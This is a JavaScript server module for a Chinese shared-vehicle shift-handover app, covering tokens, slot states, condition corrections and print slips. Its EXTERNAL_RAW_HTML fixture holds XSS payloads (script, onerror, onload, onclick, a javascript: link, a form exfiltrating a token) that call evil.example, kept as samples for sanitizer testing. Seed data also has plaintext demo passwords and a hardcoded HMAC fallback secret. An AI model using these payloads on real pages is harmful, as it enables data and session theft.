/**
 * 同车轮班交接 · 服务端领域模块（零依赖 ESM，Node 22 直接运行）。
 *
 * 这是轮班模块的单一事实源：
 *  - 三条时段（SH-S1/S2/S3）与两条同名驾驶人记录（张伟，工号 ZW-0101 / ZW-0202）；
 *  - 混有车况、私密备注与恶意载荷的“外来富文本”原始样本（服务端只存原文，
 *    浏览器渲染前必须经 src/shift/sanitize.ts 白名单消毒）；
 *  - 授权、迟到交还、车况更正发布、撤回 / 重新交付等待、打印联快照等状态规则。
 *
 * scripts/shift-verify.mjs 直接导入本文件的标记常量做断言；server/shift-api.mjs
 * 负责 HTTP 与 JSON 文件持久化；Vite 开发中间件复用同一个 handler。
 */
import crypto from 'node:crypto';
import fs from 'node:fs';
import path from 'node:path';

export const DATA_VERSION = 1;

/** 端到端断言使用的稳定内容标记（均为样本中的原文子串）。 */
export const SHIFT_MARKERS = {
  /** 外来稿 CV-EXT-1 中的旧车况（更正前）。 */
  oldTire: '右前轮胎压实测 1.9 bar',
  /** 批准更正 / 重新交付稿中的新车况。 */
  newTire: '右前轮胎压已补至 2.5 bar',
  /** 外来稿中混入的私密备注（重新交付稿已移除）。 */
  privateNote: '私密备注：备用充电卡尾号 8821',
  privateCard: '尾号 8821',
  /** 样本中保留的合法链接主机。 */
  legalLinkHost: 'handbook.example.cn',
  /** 恶意载荷试图外联的主机（消毒后不得出现任何请求）。 */
  evilHost: 'evil.example',
  /** 同名驾驶人的两个工号。 */
  badgeZhang1: 'ZW-0101',
  badgeZhang2: 'ZW-0202',
};

const MIN = 60_000;

function isoAt(ms) {
  return new Date(ms).toISOString();
}

/**
 * 外来调度系统导入的富文本：刻意混合
 *  1) 公共车况（轮胎气压异常等）；
 *  2) 交钥匙说明；
 *  3) 私密备注；
 *  4) 多种活跃/危险载荷（script、img onerror、svg onload、javascript: 链接、
 *     data: 链接、form+button 交接控件、iframe、事件属性）。
 * 任何渲染路径都不得直接使用本字符串——必须先消毒。
 */
export const EXTERNAL_RAW_HTML = `
<h2>同车轮班交接说明（外来调度系统导入稿）</h2>
<p class="feed-meta">车辆 RT-7788（京A·R7788）｜钥匙柜 K-31-08｜导入批次 FLEET-FEED-20261209-07</p>

<h3>一、本段车况（公共信息）</h3>
<ul>
  <li>右前轮胎压实测 1.9 bar，低于标准 2.3 bar，请下一位接任司机优先补压并复核。<span class="cond-flag">异常</span></li>
  <li>右后保险杠有旧划痕（已拍照备案）；刹车、灯光、内饰、电量（86%）均正常。</li>
  <li>车载充电线在后备箱左侧网兜内。</li>
</ul>

<h3>二、交钥匙说明</h3>
<ol>
  <li>车钥匙存于钥匙柜 K-31-08，钥匙标签 KEY-K31-08；交接时当面核对柜号与标签。</li>
  <li>现任司机与下一位按五项车况逐项检查，确认后在独立打印联上签字。</li>
  <li>交还时把钥匙放回同一柜格，并在取还车台登记实际交还时间。</li>
</ol>

<p>站务规范链接（外来稿自带）：<a href="https://handbook.example.cn/shift/key-handover">《同车轮班交钥匙规范》</a></p>

<h3>三、外来稿混入的私密备注</h3>
<blockquote>私密备注：备用充电卡尾号 8821 放在钥匙盒夹层；张师傅个人电话 138****1001。此段仅限本时段有权驾驶人阅读，不得转发到群聊。</blockquote>

<!-- 以下为外来富文本中夹带的不可信内容样本：消毒器必须全部移除或无害化 -->
<script>
  window.__SHIFT_EVIL__ = 'script-ran';
  try { fetch('https://evil.example/shift-exfil?kind=script&t=' + encodeURIComponent(document.title)); } catch (e) {}
<\/script>
<img src="https://evil.example/track.png" alt="" width="1" height="1"
  onerror="window.__SHIFT_IMG_EVIL__=1;fetch('https://evil.example/img-beacon')" />
<svg xmlns="http://www.w3.org/2000/svg" width="0" height="0" onload="window.__SHIFT_SVG_EVIL__=1;fetch('https://evil.example/svg-beacon')">
  <script>window.__SHIFT_SVG_INNER__ = 1;<\/script>
</svg>
<iframe src="https://evil.example/frame" width="1" height="1"></iframe>
<form action="https://evil.example/form-exfil" method="post">
  <input type="hidden" name="token" value="stolen-token" />
  <button type="submit">一键接管交接（外来控件）</button>
</form>
<button type="button" onclick="window.__SHIFT_BTN_EVIL__=1;fetch('https://evil.example/btn-beacon')">外来说明里的交接按钮</button>
<p onmouseover="fetch('https://evil.example/hover-beacon')">把鼠标移到这段文字上也会触发请求（事件属性样本）。</p>
<p><a href="javascript:fetch('https://evil.example/link-js')">点击领取交接钥匙（javascript 伪链接）</a></p>
<p><a href="data:text/html;base64,PHNjcmlwdD5hbGVydCgxKTwvc2NyaXB0Pg==">data 协议伪链接</a></p>
<p><a href="  JaVaScRiPt:alert(1) ">大小写/空白混淆伪链接</a></p>
<style>body{background:url('https://evil.example/style-bg.png')}</style>
`;

/** 台员批准的“共用车况更正”新稿（v2）：只改车况结论，保留交钥匙说明。 */
export const CORRECTION_RAW_HTML = `
<h3>车况更正（站务已批准 · CV-CORR-2）</h3>
<p>共用车况更正：经台员与下一任司机复测，<strong>右前轮胎压已补至 2.5 bar</strong>，达到 2.3 bar 标准；原“右前轮胎压实测 1.9 bar”的记录作为历史保留，后续时段以本更正为准。右后保险杠旧划痕维持已备案状态。</p>
<ul>
  <li>交钥匙：钥匙柜 K-31-08 / 标签 KEY-K31-08，当面核对。</li>
  <li>接任流程：绕车一周 + 五项车况检查 + 打印联签字。</li>
</ul>
<p><a href="https://handbook.example.cn/condition-correction">车况更正复核流程（站务合法链接）</a></p>
`;

/** 撤回后重新交付的批准稿（v3）：采用已更正车况，并移除私密备注。 */
export const REDELIVERY_RAW_HTML = `
<h3>重新交付 · 已批准轮班交接说明（CV-RED-3）</h3>
<p>本时段原外来说明已撤回，现按站务批准重新交付：<strong>右前轮胎压已补至 2.5 bar</strong>；右后保险杠旧划痕已拍照备案；刹车、灯光、内饰正常，电量 86%。</p>
<ul>
  <li>钥匙：钥匙柜 K-31-08，标签 KEY-K31-08，取车与交还时均核对。</li>
  <li>车况五项（外观 / 轮胎 / 电量燃油 / 内饰 / 灯光刹车）逐项确认，异常当场记录。</li>
  <li>本稿为站务 cleaned 版本，不含任何私人备注；私密事项由取还车台台员当面口头交接。</li>
</ul>
<p>流程疑问见 <a href="https://handbook.example.cn/shift-redelivery">同车轮班交接规范（合法链接）</a>。</p>
`;

export class ApiError extends Error {
  constructor(status, code, message) {
    super(message);
    this.status = status;
    this.code = code;
  }
}

export function newCap() {
  return crypto.randomBytes(12).toString('hex');
}

export function sha256Hex(text) {
  return crypto.createHash('sha256').update(String(text)).digest('hex');
}

const TOKEN_SECRET = process.env.SHIFT_TOKEN_SECRET || 'station-shift-demo-hmac-v1';

function b64urlJson(obj) {
  return Buffer.from(JSON.stringify(obj), 'utf8').toString('base64url');
}

export function issueToken(payload) {
  const body = b64urlJson({ ...payload, iat: Date.now() });
  const sig = crypto.createHmac('sha256', TOKEN_SECRET).update(body).digest('base64url');
  return `${body}.${sig}`;
}

export function verifyToken(token) {
  try {
    const parts = String(token || '').split('.');
    if (parts.length !== 2) return null;
    const [body, sig] = parts;
    const expect = crypto.createHmac('sha256', TOKEN_SECRET).update(body).digest('base64url');
    const a = Buffer.from(sig);
    const b = Buffer.from(expect);
    if (a.length !== b.length || !crypto.timingSafeEqual(a, b)) return null;
    return JSON.parse(Buffer.from(body, 'base64url').toString('utf8'));
  } catch {
    return null;
  }
}

function publicDriver(d) {
  const { password: _password, ...pub } = d;
  return pub;
}

/** 构建一份确定性的种子状态；所有时间相对构建时刻偏移，保证三种时段状态可复现。 */
export function buildSeedState(now = Date.now()) {
  const vehicle = {
    id: 'RT-7788',
    plate: '京A·R7788',
    plateAr: 'بكين A · R7788',
    name: '同车轮班纯电轿车',
    nameAr: 'سيارة كهربائية لمناوبة السائقين',
    cabinetNo: 'K-31-08',
    keyTag: 'KEY-K31-08',
    stationZh: '海湾共享车辆站（3 号网点 · 取还车台）',
    stationAr: 'محطة الخليج للسيارات المشتركة (الفرع 3 · مكتب الاستلام والإرجاع)',
  };

  // 两条同名驾驶人记录：姓名都是“张伟”，但工号 / 账号 / 手机 / 车队不同。
  const drivers = [
    {
      id: 'DRV-ZW1',
      username: 'zhang.wei1',
      password: 'zw123456',
      name: '张伟',
      nameAr: 'تشانغ وي',
      badge: SHIFT_MARKERS.badgeZhang1,
      phone: '13800011001',
      phoneMask: '138****1001',
      team: '轮班一组 · 早班',
      license: 'JZ-110105-2016-0441',
    },
    {
      id: 'DRV-ZW2',
      username: 'zhang.wei2',
      password: 'zw123456',
      name: '张伟',
      nameAr: 'تشانغ وي',
      badge: SHIFT_MARKERS.badgeZhang2,
      phone: '13900022002',
      phoneMask: '139****2002',
      team: '轮班二组 · 中班',
      license: 'JZ-110105-2019-0872',
    },
    {
      id: 'DRV-LN',
      username: 'li.na',
      password: 'ln123456',
      name: '李娜',
      nameAr: 'لي نا',
      badge: 'LN-0303',
      phone: '13700033003',
      phoneMask: '137****3003',
      team: '轮班三组 · 晚班',
      license: 'JZ-110105-2021-1188',
    },
  ];

  const deskAccount = {
    id: 'DSK-ZM',
    username: 'desk01',
    password: 'desk1234',
    name: '周敏',
    role: 'desk',
    badge: 'DESK-001',
    title: '取还车台员',
  };

  // 连续轮换链：S1（已结束 50 分钟、交还待确认）→ S2（正在进行，现任张伟②）→ S3（未开始，李娜）。
  const slotDefs = [
    {
      id: 'SH-S1', index: 1, code: 'S1', titleZh: '第 1 时段 · 早班（06:00–10:00 计划档）', titleAr: 'الفترة 1 · الصباحية',
      driverId: 'DRV-ZW1', startOffsetMin: -230, endOffsetMin: -50,
      planNote: '早段接车：五项车况检查 → 钥匙入柜 K-31-08；本段实际交还由台员在取还车台补确认。',
    },
    {
      id: 'SH-S2', index: 2, code: 'S2', titleZh: '第 2 时段 · 中班（10:00–14:00 计划档）', titleAr: 'الفترة 2 · المتوسطة',
      driverId: 'DRV-ZW2', startOffsetMin: -50, endOffsetMin: 130,
      planNote: '现任司机张伟（ZW-0202）承接 S1；本段说明来自同一外来富文本，含车况与私密备注。',
    },
    {
      id: 'SH-S3', index: 3, code: 'S3', titleZh: '第 3 时段 · 晚班（14:00–18:00 计划档）', titleAr: 'الفترة 3 · المسائية',
      driverId: 'DRV-LN', startOffsetMin: 130, endOffsetMin: 310,
      planNote: '后续时段，接任司机李娜；车况更正批准后应使用新内容。',
    },
  ];

  const slots = slotDefs.map((d) => {
    const startMs = now + d.startOffsetMin * MIN;
    const endMs = now + d.endOffsetMin * MIN;
    return {
      id: d.id,
      index: d.index,
      code: d.code,
      titleZh: d.titleZh,
      titleAr: d.titleAr,
      planNote: d.planNote,
      vehicleId: vehicle.id,
      driverId: d.driverId,
      startMs,
      endMs,
      startIso: isoAt(startMs),
      endIso: isoAt(endMs),
      activeVersionId: 'CV-EXT-1',
      instructionState: 'active',
      actualReturn: null,
      printedSlipIds: [],
      redelivery: null,
    };
  });

  const versions = [
    {
      id: 'CV-EXT-1',
      kind: 'external-import',
      status: 'approved',
      title: '外来调度系统导入 · 同车轮班交接说明（原始富文本）',
      rawHtml: EXTERNAL_RAW_HTML,
      note: '外来富文本，车况与私密备注混排，并含不可信载荷样本；仅可在消毒后渲染。',
      createdAtMs: now - 240 * MIN,
      approvedBy: 'external-fleet-feed',
    },
  ];

  return {
    dataVersion: DATA_VERSION,
    seededAtMs: now,
    vehicle,
    deskAccount,
    drivers,
    slots,
    versions,
    slips: [],
    copies: [],
    events: [
      { id: 'EV-1', type: 'seed-plan', atMs: now - 240 * MIN, byName: '系统', detail: '已生成三条时段轮替计划与两条同名驾驶人记录' },
    ],
    seq: { version: 1, slip: 0, copy: 0, event: 1 },
    templates: { correctionHtml: CORRECTION_RAW_HTML },
  };
}

/** 按调用方身份裁剪状态：驾驶人拿不到任何原始富文本 / 打印联快照 / 账号密码。 */
export function projectState(state, auth) {
  const base = {
    ...state,
    deskAccount: null,
    drivers: state.drivers.map(publicDriver),
    versions: state.versions.map((v) => ({
      id: v.id, kind: v.kind, status: v.status, title: v.title, note: v.note,
      createdAtMs: v.createdAtMs, approvedBy: v.approvedBy,
    })),
    slips: [],
    copies: [],
    templates: null,
  };
  if (auth?.kind === 'desk') {
    return {
      ...state,
      deskAccount: {
        id: state.deskAccount.id, username: state.deskAccount.username, name: state.deskAccount.name,
        role: state.deskAccount.role, badge: state.deskAccount.badge, title: state.deskAccount.title,
      },
      drivers: state.drivers.map(publicDriver),
    };
  }
  return base;
}

function findSlot(state, slotId) {
  const slot = state.slots.find((s) => s.id === slotId);
  if (!slot) throw new ApiError(404, 'SLOT_NOT_FOUND', `时段不存在：${slotId}`);
  return slot;
}

function findVersion(state, versionId) {
  const v = state.versions.find((x) => x.id === versionId);
  if (!v) throw new ApiError(404, 'VERSION_NOT_FOUND', `内容版本不存在：${versionId}`);
  return v;
}

function addEvent(state, ev) {
  state.seq.event += 1;
  state.events.push({ id: `EV-${state.seq.event}`, atMs: Date.now(), ...ev });
  if (state.events.length > 200) state.events.splice(0, state.events.length - 200);
}

function requireDriverOwner(slot, auth) {
  if (auth?.kind !== 'driver' || auth.id !== slot.driverId) {
    throw new ApiError(403, 'FORBIDDEN_SLOT', '无权查看该时段：打印联与网页说明仅对该时段登记的驾驶人开放（同名不自动授权）');
  }
}

/* ---------------- 鉴权 ---------------- */

export function loginDriver(state, username, password) {
  const d = state.drivers.find((x) => x.username === String(username || '').trim());
  if (!d || d.password !== password) {
    throw new ApiError(401, 'BAD_CREDENTIALS', '驾驶人账号或密码不正确；两条同名记录请用工号 / 账号区分');
  }
  const auth = { kind: 'driver', id: d.id, username: d.username, name: d.name, badge: d.badge };
  return { token: issueToken(auth), auth };
}

export function loginDesk(state, username, password) {
  const d = state.deskAccount;
  if (username !== d.username || password !== d.password) {
    throw new ApiError(401, 'BAD_CREDENTIALS', '台员账号或密码不正确，请使用 README 中的取还车台测试账号');
  }
  const auth = { kind: 'desk', id: d.id, username: d.username, name: d.name, badge: d.badge, title: d.title };
  return { token: issueToken(auth), auth };
}

/* ---------------- 查询 ---------------- */

export function getInstruction(state, slotId, auth) {
  const slot = findSlot(state, slotId);
  if (auth?.kind !== 'desk') {
    requireDriverOwner(slot, auth);
    // 已交还结束的时段：驾驶人不能重新取得说明（台员仍可查档）。
    if (slot.actualReturn) {
      throw new ApiError(409, 'SLOT_CLOSED', '该时段已完成实际交还并结束，驾驶人不能重新取得交接说明；已签发的打印联仍可凭联号凭证核验当时内容');
    }
    // 撤回 / 重新交付等待期间：正文对外不可见（网页同样不请求、不渲染）。
    if (slot.instructionState === 'withdrawn') {
      throw new ApiError(409, 'INSTRUCTION_WITHDRAWN', '该时段说明已被台员撤回，撤回期间不提供正文，请等待重新交付');
    }
    if (slot.instructionState === 'pending_redelivery') {
      throw new ApiError(409, 'REDELIVERY_PENDING', '该时段说明正在等待台员重新交付，交付后才可查看');
    }
  }
  const version = findVersion(state, slot.activeVersionId);
  return { slot, version };
}

export function getSlip(state, slipId, { cap, auth }) {
  const slip = state.slips.find((x) => x.id === slipId);
  if (!slip) throw new ApiError(404, 'SLIP_NOT_FOUND', `打印联不存在：${slipId}`);
  if (cap && slip.cap === cap) return slip; // 独立打印联的能力链接（仅授予持联人）
  if (auth?.kind === 'desk') return slip;
  if (auth?.kind === 'driver' && auth.id === slip.driverId) return slip;
  throw new ApiError(403, 'FORBIDDEN_SLIP', '无权打开该打印联：请使用本人时段的打印联链接');
}

export function getCopy(state, copyId, { cap, auth }) {
  const copy = state.copies.find((x) => x.id === copyId);
  if (!copy) throw new ApiError(404, 'COPY_NOT_FOUND', `复制稿不存在：${copyId}`);
  if (cap && copy.cap === cap) return copy;
  if (auth?.kind === 'desk') return copy;
  if (auth?.kind === 'driver' && auth.id === copy.driverId) return copy;
  throw new ApiError(403, 'FORBIDDEN_COPY', '无权打开该复制稿');
}

/* ---------------- 动作 ---------------- */

/** 实际交还确认；迟到确认只作用于被指定的原时段。 */
export function confirmReturn(state, body, auth) {
  const slot = findSlot(state, body.slotId);
  if (auth?.kind !== 'desk') requireDriverOwner(slot, auth);
  if (slot.actualReturn) {
    throw new ApiError(409, 'ALREADY_RETURNED', '该时段已有交还确认，不能重复登记');
  }
  if (!body.keyReturned || !body.conditionConfirmed) {
    throw new ApiError(400, 'RETURN_CHECKBOX_REQUIRED', '请先确认钥匙已归还、车况已复核');
  }
  const actualAtMs = Number.isFinite(Number(body.actualAtMs)) ? Number(body.actualAtMs) : Date.now();
  const late = actualAtMs > slot.endMs;
  const lateMinutes = late ? Math.max(1, Math.round((actualAtMs - slot.endMs) / MIN)) : 0;
  slot.actualReturn = {
    atMs: actualAtMs,
    atIso: isoAt(actualAtMs),
    late,
    lateMinutes,
    keyReturned: true,
    conditionConfirmed: true,
    note: String(body.note || '').slice(0, 500),
    confirmedById: auth.id,
    confirmerName: auth.name,
    confirmerRole: auth.kind,
  };
  addEvent(state, {
    type: 'return-confirmed', slotId: slot.id, byName: auth.name,
    detail: `实际交还确认${late ? `（迟到 ${lateMinutes} 分钟）` : '（准点）'}，仅登记原时段 ${slot.id}`,
  });
  return slot;
}

/**
 * 批准共用车况更正并发布：
 *  - 已有打印联的时段：其打印联快照不变（回执自证当时内容），时段当前版本也保留；
 *  - 未打印且未结束的后续时段：切换到已批准新内容。
 */
export function approveCorrection(state, body, auth) {
  if (auth?.kind !== 'desk') throw new ApiError(403, 'FORBIDDEN', '仅取还车台台员可批准车况更正');
  const rawHtml = String(body.rawHtml || '');
  if (rawHtml.replace(/<[^>]*>/g, '').trim().length < 12) {
    throw new ApiError(400, 'CORRECTION_TOO_SHORT', '更正内容过短');
  }
  state.seq.version += 1;
  const version = {
    id: `CV-CORR-${state.seq.version}`,
    kind: 'correction',
    status: 'approved',
    title: String(body.title || '共用车况更正（站务已批准）').slice(0, 120),
    rawHtml,
    note: String(body.note || '').slice(0, 300),
    createdAtMs: Date.now(),
    approvedBy: auth.name,
  };
  state.versions.push(version);

  const publishedTo = [];
  for (const slot of state.slots) {
    const hasPrint = slot.printedSlipIds.length > 0;
    const closed = !!slot.actualReturn;
    if (!hasPrint && !closed && slot.instructionState === 'active') {
      slot.activeVersionId = version.id;
      slot.correctionVersionId = version.id;
      publishedTo.push(slot.id);
    }
  }
  addEvent(state, {
    type: 'correction-approved', byName: auth.name,
    detail: `批准 ${version.id}；新内容发布到未打印后续时段：${publishedTo.join('、') || '无'}；已打印联快照保持不变`,
  });
  return { version, publishedTo };
}

/** 台员撤回某时段当前说明（撤回后驾驶人只见撤回状态，不显示正文）。 */
export function withdrawInstruction(state, slotId, auth) {
  if (auth?.kind !== 'desk') throw new ApiError(403, 'FORBIDDEN', '仅台员可撤回说明');
  const slot = findSlot(state, slotId);
  if (slot.actualReturn) throw new ApiError(409, 'SLOT_CLOSED', '已结束时段不能撤回');
  if (slot.instructionState !== 'active') {
    throw new ApiError(409, 'BAD_STATE', `时段当前状态为 ${slot.instructionState}，无需重复撤回`);
  }
  slot.instructionState = 'withdrawn';
  slot.withdrawnAtMs = Date.now();
  addEvent(state, { type: 'instruction-withdrawn', slotId: slot.id, byName: auth.name, detail: '该时段交接说明已撤回，驾驶人端停止展示正文' });
  return slot;
}

/** 驾驶人申请重新交付：进入“等待台员重新交付”状态。 */
export function requestRedelivery(state, slotId, auth) {
  const slot = findSlot(state, slotId);
  requireDriverOwner(slot, auth);
  if (slot.actualReturn) throw new ApiError(409, 'SLOT_CLOSED', '时段已结束，不能申请重新交付');
  if (slot.instructionState === 'pending_redelivery') return slot; // 幂等
  if (slot.instructionState !== 'withdrawn') {
    throw new ApiError(409, 'BAD_STATE', '仅在说明被撤回后可申请重新交付');
  }
  slot.instructionState = 'pending_redelivery';
  slot.redelivery = { status: 'waiting', requestedAtMs: Date.now(), requestedByName: auth.name };
  addEvent(state, { type: 'redelivery-requested', slotId: slot.id, byName: auth.name, detail: '驾驶人申请重新交付，等待台员处理' });
  return slot;
}

/** 台员完成重新交付：生成批准新稿并恢复正文。 */
export function redeliverInstruction(state, slotId, auth) {
  if (auth?.kind !== 'desk') throw new ApiError(403, 'FORBIDDEN', '仅台员可重新交付');
  const slot = findSlot(state, slotId);
  if (slot.actualReturn) throw new ApiError(409, 'SLOT_CLOSED', '已结束时段不能重新交付');
  if (slot.instructionState === 'active') {
    throw new ApiError(409, 'BAD_STATE', '该时段说明处于可用状态，无需重新交付');
  }
  state.seq.version += 1;
  const version = {
    id: `CV-RED-${state.seq.version}`,
    kind: 'redelivery',
    status: 'approved',
    title: '撤回后重新交付 · 已批准轮班交接说明',
    rawHtml: REDELIVERY_RAW_HTML,
    note: '站务清理外来稿中的私密备注并采用已批准车况更正',
    createdAtMs: Date.now(),
    approvedBy: auth.name,
  };
  state.versions.push(version);
  const prev = slot.redelivery || {};
  slot.activeVersionId = version.id;
  slot.instructionState = 'active';
  slot.redelivery = {
    status: 'delivered',
    requestedAtMs: prev.requestedAtMs ?? null,
    requestedByName: prev.requestedByName ?? null,
    deliveredAtMs: Date.now(),
    deliveredBy: auth.name,
    versionId: version.id,
  };
  addEvent(state, { type: 'redelivered', slotId: slot.id, byName: auth.name, detail: `已重新交付 ${version.id}` });
  return { slot, version };
}

/** 已结束司机尝试重新取得说明：统一 409（UI 展示拒绝）。 */
export function requestReobtain(state, slotId, auth) {
  const slot = findSlot(state, slotId);
  requireDriverOwner(slot, auth);
  if (slot.actualReturn) {
    throw new ApiError(409, 'SLOT_CLOSED', '已结束司机不能重新取得该时段说明');
  }
  return { ok: true };
}

/** 签发独立打印联：把当前批准版本的消毒后正文冻结为快照。 */
export function issueSlip(state, body, auth) {
  const slot = findSlot(state, body.slotId);
  if (auth?.kind !== 'desk') requireDriverOwner(slot, auth);
  if (auth?.kind === 'driver' && slot.actualReturn) {
    throw new ApiError(409, 'SLOT_CLOSED', '时段已结束，不能再签发新的打印联');
  }
  const snapshotHtml = String(body.snapshotHtml || '');
  if (snapshotHtml.trim().length < 4) throw new ApiError(400, 'SNAPSHOT_EMPTY', '打印联内容为空');
  const version = findVersion(state, slot.activeVersionId);
  const driver = state.drivers.find((d) => d.id === slot.driverId);
  state.seq.slip += 1;
  const slip = {
    id: `SLIP-${String(state.seq.slip).padStart(3, '0')}`,
    slotId: slot.id,
    driverId: driver.id,
    driverName: driver.name,
    driverBadge: driver.badge,
    driverPhoneMask: driver.phoneMask,
    vehicleId: state.vehicle.id,
    vehiclePlate: state.vehicle.plate,
    vehicleCabinet: state.vehicle.cabinetNo,
    vehicleKeyTag: state.vehicle.keyTag,
    stationZh: state.vehicle.stationZh,
    stationAr: state.vehicle.stationAr,
    slotCode: slot.code,
    slotTitleZh: slot.titleZh,
    slotTitleAr: slot.titleAr,
    slotStartIso: slot.startIso,
    slotEndIso: slot.endIso,
    slotStartMs: slot.startMs,
    slotEndMs: slot.endMs,
    versionId: version.id,
    versionTitle: version.title,
    cap: newCap(),
    snapshotHtml,
    text: String(body.text || '').slice(0, 20000),
    contentHash: sha256Hex(snapshotHtml),
    issuedAtMs: Date.now(),
    issuedBy: auth.name,
    printCount: 0,
    firstPrintedAtMs: null,
  };
  state.slips.push(slip);
  slot.printedSlipIds.push(slip.id);
  addEvent(state, { type: 'slip-issued', slotId: slot.id, byName: auth.name, detail: `${slip.id} 冻结 ${version.id} 快照（hash ${slip.contentHash.slice(0, 12)}…）` });
  return slip;
}

export function markSlipPrinted(state, slipId, cap) {
  const slip = state.slips.find((x) => x.id === slipId);
  if (!slip) throw new ApiError(404, 'SLIP_NOT_FOUND', `打印联不存在：${slipId}`);
  if (cap && slip.cap !== cap) throw new ApiError(403, 'FORBIDDEN_SLIP', '打印联凭证不匹配');
  slip.printCount += 1;
  if (!slip.firstPrintedAtMs) slip.firstPrintedAtMs = Date.now();
  return { ok: true, printCount: slip.printCount };
}

/** 生成“复制稿”：复制时刻的消毒正文留档，可通过独立链接打开。 */
export function createCopy(state, body, auth) {
  const slot = findSlot(state, body.slotId);
  if (auth?.kind !== 'desk') requireDriverOwner(slot, auth);
  const html = String(body.html || '');
  if (html.trim().length < 4) throw new ApiError(400, 'COPY_EMPTY', '复制内容为空');
  state.seq.copy += 1;
  const copy = {
    id: `COPY-${String(state.seq.copy).padStart(3, '0')}`,
    cap: newCap(),
    slotId: slot.id,
    driverId: slot.driverId,
    versionId: slot.activeVersionId,
    html,
    text: String(body.text || '').slice(0, 20000),
    createdAtMs: Date.now(),
    createdBy: auth.name,
  };
  state.copies.push(copy);
  addEvent(state, { type: 'copy-created', slotId: slot.id, byName: auth.name, detail: `${copy.id} 复制稿已生成` });
  return copy;
}

/** 极简 JSON 文件持久化存储（原子替换）；无文件路径时仅内存。 */
export class ShiftStore {
  constructor(dataFile) {
    this.dataFile = dataFile || null;
    this.state = this.#load();
  }

  #load() {
    if (!this.dataFile) return buildSeedState();
    try {
      const raw = fs.readFileSync(this.dataFile, 'utf8');
      const parsed = JSON.parse(raw);
      if (parsed && parsed.dataVersion === DATA_VERSION && Array.isArray(parsed.slots)) return parsed;
    } catch {
      /* 首次运行或文件损坏 → 重建种子 */
    }
    const seeded = buildSeedState();
    this.#persist(seeded);
    return seeded;
  }

  reset() {
    this.state = buildSeedState();
    this.#persist(this.state);
    return this.state;
  }

  persist() {
    this.#persist(this.state);
  }

  #persist(state) {
    if (!this.dataFile) return;
    try {
      fs.mkdirSync(path.dirname(this.dataFile), { recursive: true });
      const tmp = `${this.dataFile}.tmp`;
      fs.writeFileSync(tmp, JSON.stringify(state, null, 2), 'utf8');
      fs.renameSync(tmp, this.dataFile);
    } catch (e) {
      console.error('[shift-store] persist failed:', e && e.message ? e.message : e);
    }
  }
}
